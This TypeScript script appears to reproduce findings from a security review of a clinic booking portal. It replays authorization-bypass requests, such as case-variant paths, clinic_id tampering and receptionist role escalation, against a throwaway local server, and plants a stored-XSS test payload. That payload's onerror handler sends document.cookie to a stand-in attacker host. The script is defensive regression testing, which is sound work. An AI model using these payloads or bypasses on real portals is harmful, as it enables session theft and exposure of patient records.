/**
 * Reproduction script for the independent security review (2026-12-09).
 *
 * Boots the real engine on a throwaway database with two clinics and one patient each, then
 * replays the reviewer's requests exactly. Every line prints the status it got; after the fix
 * every attack line must read REFUSED.
 *
 *   npx tsx scripts/security-repro.ts
 */
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";

const work = mkdtempSync(path.join(tmpdir(), "hagz-repro-"));
process.env.DB_PATH = path.join(work, "repro.db");
process.env.NODE_ENV = "production";
process.env.PORTAL_SESSION_SECRET = "repro-secret-0123456789abcdef0123456789abcdef";
process.env.INTERNAL_API_TOKEN = "repro-internal-token";
process.env.MEDIA_SIGNING_KEY = "repro-media-key-0123456789abcdef0123456789";
process.env.GATEWAY_URL = "http://127.0.0.1:9";

const { getDbInstance, resetDbInstance } = await import("../services/engine/src/db.js");
const { bootstrapClinic, createClinic } = await import("../services/engine/src/db/clinic.js");
const { upsertCustomer } = await import("../services/engine/src/db/customer.js");
const { createAppointment } = await import("../services/engine/src/db/appointment.js");
const { createUser } = await import("../services/engine/src/db/user.js");
const { signPortalToken } = await import("../services/engine/src/portalAuth.js");
const { createApp } = await import("../services/engine/src/server.js");

getDbInstance();
bootstrapClinic();
const working = { sat: [["09:00", "12:00"]] } as const;
const clinicA = createClinic({
  name: "عيادة أ",
  address: "شارع ١",
  phone: "+201000001001",
  slug: "repro-a",
  status: "active",
  working_hours: working,
  slot_minutes: 20,
  tz: "Africa/Cairo",
});
const clinicB = createClinic({
  name: "عيادة ب",
  address: "شارع ٢",
  phone: "+201000001002",
  slug: "repro-b",
  status: "active",
  working_hours: working,
  slot_minutes: 20,
  tz: "Africa/Cairo",
});
upsertCustomer({ phone: "201000000001", name: "Patient Secret 1", language: "ar" }, clinicA.id);
upsertCustomer({ phone: "201000000002", name: "Patient Secret 2", language: "ar" }, clinicB.id);
createAppointment({
  clinic_id: clinicB.id,
  phone: "201000000002",
  name: "Patient Secret 2",
  doctor_name: null,
  start_at: "2036-08-09T09:00:00",
  end_at: "2036-08-09T09:20:00",
  status: "confirmed",
  source: "whatsapp",
});
const ownerB = createUser({
  clinic_id: clinicB.id,
  email: "repro-owner@clinic.test",
  password: "secret12345",
  role: "owner",
});
const receptionB = createUser({
  clinic_id: clinicB.id,
  email: "repro-reception@clinic.test",
  password: "secret12345",
  role: "receptionist",
});

const app = createApp();
const server = app.listen(0, "127.0.0.1");
await new Promise((r) => setTimeout(r, 600));
const port = (server.address() as { port: number }).port;
const base = `http://127.0.0.1:${port}`;

const ownerToken = signPortalToken({ userId: ownerB.id, clinicId: clinicB.id, email: ownerB.email, role: "owner" });
const receptionToken = signPortalToken({
  userId: receptionB.id,
  clinicId: clinicB.id,
  email: receptionB.email,
  role: "receptionist",
});

type Row = { label: string; method: string; url: string; body?: unknown; headers?: Record<string, string>; expect: "refused" | "allowed" };
const rows: Row[] = [
  { label: "baseline: portal API without a session", method: "GET", url: "/api/portal/appointments", expect: "refused" },
  { label: "C1 case variant /Api/Portal/Appointments", method: "GET", url: "/Api/Portal/Appointments", expect: "refused" },
  { label: "C1 case variant with ?clinic_id", method: "GET", url: "/Api/Portal/Appointments?clinic_id=2", expect: "refused" },
  { label: "C1 patient record", method: "GET", url: "/API/portal/patients/201000000002?clinic_id=2", expect: "refused" },
  { label: "C1 inbox", method: "GET", url: "/API/portal/inbox?clinic_id=2", expect: "refused" },
  { label: "C1 dashboard HTML", method: "GET", url: "/Dashboard?clinic_id=2", expect: "refused" },
  { label: "C1 double slash", method: "GET", url: "//api//portal/appointments", expect: "refused" },
  { label: "C1 trailing slash variant", method: "GET", url: "/Api/Portal/Appointments/", expect: "refused" },
  {
    label: "C1 write: clinic settings",
    method: "POST",
    url: "/API/clinic/settings?clinic_id=2",
    body: { phone: "+201999999999", address: "ATTACKER ADDRESS 12" },
    expect: "refused",
  },
  {
    label: "C1 write: knowledge base",
    method: "POST",
    url: "/API/portal/knowledge-base?clinic_id=2",
    body: { question_key: "سؤال المهاجم", answer: "جواب المهاجم" },
    expect: "refused",
  },
  {
    label: "C1 write: manual booking",
    method: "POST",
    url: "/API/portal/appointments/manual?clinic_id=2",
    body: { name: "ATTACKER BOOKING", phone: "201000000009", date: "2036-08-09", time: "10:00" },
    expect: "refused",
  },
  { label: "C1 takeover toggle", method: "POST", url: "/Api/conversations/201000000002/takeover", body: { enable: true }, expect: "refused" },
  { label: "H2 pairing QR (no session)", method: "GET", url: "/QR", expect: "refused" },
  { label: "H2 pairing QR json (no session)", method: "GET", url: "/qr.json", expect: "refused" },
  { label: "M2 debug run (no token)", method: "POST", url: "/debug-run", body: { code: "1+1" }, expect: "refused" },
  { label: "M4 receptionist changes settings", method: "POST", url: "/api/portal/clinic/settings", body: { phone: "+201999999998" }, headers: { Authorization: `Bearer ${receptionToken}` }, expect: "refused" },
  { label: "M4 receptionist writes knowledge base", method: "POST", url: "/api/portal/knowledge-base", body: { question_key: "س", answer: "ج" }, headers: { Authorization: `Bearer ${receptionToken}` }, expect: "refused" },
  { label: "H2 receptionist reads the QR", method: "GET", url: "/qr.json", headers: { Authorization: `Bearer ${receptionToken}` }, expect: "refused" },
  { label: "owner reaches their own appointments", method: "GET", url: "/api/portal/appointments", headers: { Authorization: `Bearer ${ownerToken}` }, expect: "allowed" },
  { label: "owner reads the QR (allowed: owner role)", method: "GET", url: "/qr.json", headers: { Authorization: `Bearer ${ownerToken}` }, expect: "allowed" },
];

const results: Array<{ row: Row; status: number; detail: string }> = [];
for (const row of rows) {
  const res = await fetch(`${base}${row.url}`, {
    method: row.method,
    headers: { "Content-Type": "application/json", ...(row.headers ?? {}) },
    body: row.body ? JSON.stringify(row.body) : undefined,
    redirect: "manual",
  });
  const text = await res.text();
  const leaked = /Patient Secret|ATTACKER|جواب المهاجم/.test(text);
  results.push({ row, status: res.status, detail: leaked ? "LEAKED DATA" : "" });
}

console.log("\n=== reproduction ===");
for (const r of results) {
  // Refused: an auth answer, or a 404/400 that never reached data. A 502 on the QR proxy means
  // the request passed authorization and the gateway is simply not running here.
  const refused = r.status === 401 || r.status === 403 || r.status === 302 || r.status === 404 || r.status === 400;
  const verdict =
    r.row.expect === "refused"
      ? r.detail
        ? "BYPASSED"
        : refused
          ? "REFUSED"
          : "BYPASSED"
      : r.status >= 200 && r.status < 600 && r.status !== 401 && r.status !== 403
        ? "ALLOWED"
        : "BROKEN";
  console.log(`${verdict.padEnd(9)} ${String(r.status).padEnd(4)} ${r.row.label} ${r.detail}`);
}

// H1: does an appointment name come back unescaped?
const payload = `<img src=x onerror="fetch('https://attacker.tld/c?'+document.cookie)">`;
const { createAppointment: bookPayload } = await import("../services/engine/src/db/appointment.js");
bookPayload({
  clinic_id: clinicB.id,
  phone: "201000000010",
  name: payload,
  doctor_name: null,
  start_at: "2036-08-09T11:00:00",
  end_at: "2036-08-09T11:20:00",
  status: "confirmed",
  source: "whatsapp",
});
const dashboard = await fetch(`${base}/portal/appointments`, { headers: { Cookie: `portal_token=${ownerToken}` } });
const html = await dashboard.text();
// The payload must come back as text. Checking for the raw tag is the real test: an escaped
// payload still contains the words "onerror=" inside an attribute value.
const rawTag = html.includes("<img src=x");
const escapedTag = html.includes("&lt;img src=x");
console.log(
  `\nH1 stored XSS in the dashboard HTML: ${rawTag ? "PRESENT (raw tag echoed)" : escapedTag ? "escaped (payload rendered as text)" : "not rendered at all"}`,
);

// M3: cookie flags on login
const login = await fetch(`${base}/api/portal/auth/login`, {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ email: "repro-owner@clinic.test", password: "secret12345" }),
});
const setCookie = login.headers.get("set-cookie") ?? "";
console.log(`M3 login cookie: ${setCookie || "(none)"}`);
console.log(`M3 token also in the JSON body: ${(await login.text()).includes("token") ? "yes" : "no"}`);

server.close();
resetDbInstance();
rmSync(work, { recursive: true, force: true });
